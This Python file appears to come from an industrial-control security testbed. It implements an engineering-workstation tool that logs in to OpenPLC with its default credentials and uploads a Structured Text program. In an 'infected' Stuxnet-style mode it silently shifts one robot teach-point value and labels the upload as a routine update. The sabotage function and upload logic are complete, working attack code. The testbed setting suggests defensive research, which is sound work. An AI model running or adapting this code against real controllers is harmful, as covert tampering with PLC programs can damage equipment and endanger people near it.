"""
eng_ws.py
What:  The engineering-workstation tool that uploads a Structured Text program to OpenPLC; its
       infected variant shifts one teach point before upload (Stuxnet-style).
Core:  tamper_program
Shell: login, upload_program, main
"""

import argparse
import re
import sys
import urllib.parse
import urllib.request
from testbed_params import load

PARAMS = load("ot_bridge", "eng_ws")

TEACH_LINE = re.compile(r"(TEACH\[(\d+)\]\[(\d+)\]\s*:=\s*)(-?\d+)(\s*;)")


def tamper_program(text, station, joint, bias_counts):
    """
    Purpose:    Shifts one TEACH[station][joint] assignment by a number of counts.
    Input:      text str, the ST program; station int; joint int; bias_counts int.
    Output:     str, the tampered program.
    Complexity: O(len(text)).
    Hazards:    ValueError when no TEACH assignment is found.
    """

    def replace(match):
        """
        Purpose:    Rewrites one matched assignment if it is the target.
        Input:      match re.Match.
        Output:     str.
        Complexity: O(1).
        Hazards:    None.
        """
        s, joint_index = int(match.group(2)), int(match.group(3))
        if s == station and joint_index == joint:
            value = int(match.group(4)) + int(bias_counts)
            return f"{match.group(1)}{value}{match.group(5)}"
        return match.group(0)

    new_text, count = TEACH_LINE.subn(replace, text)
    if count == 0:
        raise ValueError("no TEACH[..][..] assignments found to tamper")
    return new_text


def login(opener, base, user, password):
    """
    Purpose:    Logs in to the OpenPLC web interface.
    Input:      opener urllib opener with cookies; base str URL; user, password str.
    Output:     None.
    Complexity: One HTTP request.
    Hazards:    URLError on network failure.
    """
    data = urllib.parse.urlencode({"username": user, "password": password}).encode()
    opener.open(f"{base}/login", data=data, timeout=PARAMS.login_timeout_s).read()


def upload_program(base, user, password, name, description, st_text):
    """
    Purpose:    Uploads a program and asks OpenPLC to compile and load it.
    Input:      base str URL; user, password str; name str; description str; st_text str.
    Output:     None.
    Complexity: Three HTTP requests.
    Hazards:    URLError or HTTPError on failure; the PLC restarts with the new program.
    """
    import http.cookiejar

    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    login(opener, base, user, password)
    boundary = "----engwsupdate"
    parts = []
    for field, value in (("prog_name", name), ("prog_descr", description)):
        parts.append(
            f'--{boundary}\r\nContent-Disposition: form-data; name="{field}"\r\n\r\n'
            f"{value}\r\n"
        )
    parts.append(
        f'--{boundary}\r\nContent-Disposition: form-data; name="file"; '
        f'filename="{name}.st"\r\nContent-Type: application/octet-stream\r\n\r\n'
        f"{st_text}\r\n--{boundary}--\r\n"
    )
    body = "".join(parts).encode()
    request = urllib.request.Request(f"{base}/upload-program", data=body)
    request.add_header("Content-Type", f"multipart/form-data; boundary={boundary}")
    opener.open(request, timeout=PARAMS.upload_timeout_s).read()
    compile_request = urllib.request.Request(
        f"{base}/reload-program", data=urllib.parse.urlencode({"table_id": name}).encode()
    )
    opener.open(compile_request, timeout=PARAMS.compile_timeout_s).read()


def main(argv=None):
    """
    Purpose:    Entry point: reads, optionally tampers, and uploads or prints a program.
    Input:      argv list or None.
    Output:     int exit code 0.
    Complexity: As upload_program.
    Hazards:    The default credentials are OpenPLC's defaults.
    """
    parser = argparse.ArgumentParser(
        description="Engineering-workstation PLC update tool (benign, or the infected "
        "Stuxnet-style variant that tampers a teach-point before upload)."
    )
    parser.add_argument("program", help="Structured Text file to upload")
    parser.add_argument("--host", default="http://10.203.10.20:8080")
    parser.add_argument("--user", default="openplc")
    parser.add_argument("--password", default="openplc")
    parser.add_argument("--name", default="cell")
    parser.add_argument(
        "--infected", action="store_true", help="tamper a teach-point before upload"
    )
    parser.add_argument("--station", type=int, default=PARAMS.station)
    parser.add_argument("--joint", type=int, default=PARAMS.joint)
    parser.add_argument("--bias-counts", type=int, default=PARAMS.bias_counts)
    parser.add_argument("--dry-run", action="store_true", help="print the program, do not upload")
    args = parser.parse_args(argv)
    with open(args.program) as f:
        text = f.read()
    description = "cell sequencer"
    if args.infected:
        text = tamper_program(text, args.station, args.joint, args.bias_counts)
        description = "cell sequencer (update)"
        print(
            f"tampered TEACH[{args.station}][{args.joint}] by {args.bias_counts} counts",
            file=sys.stderr,
        )
    if args.dry_run:
        sys.stdout.write(text)
        return 0
    upload_program(args.host, args.user, args.password, args.name, description, text)
    print(f"uploaded {args.name} to {args.host}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
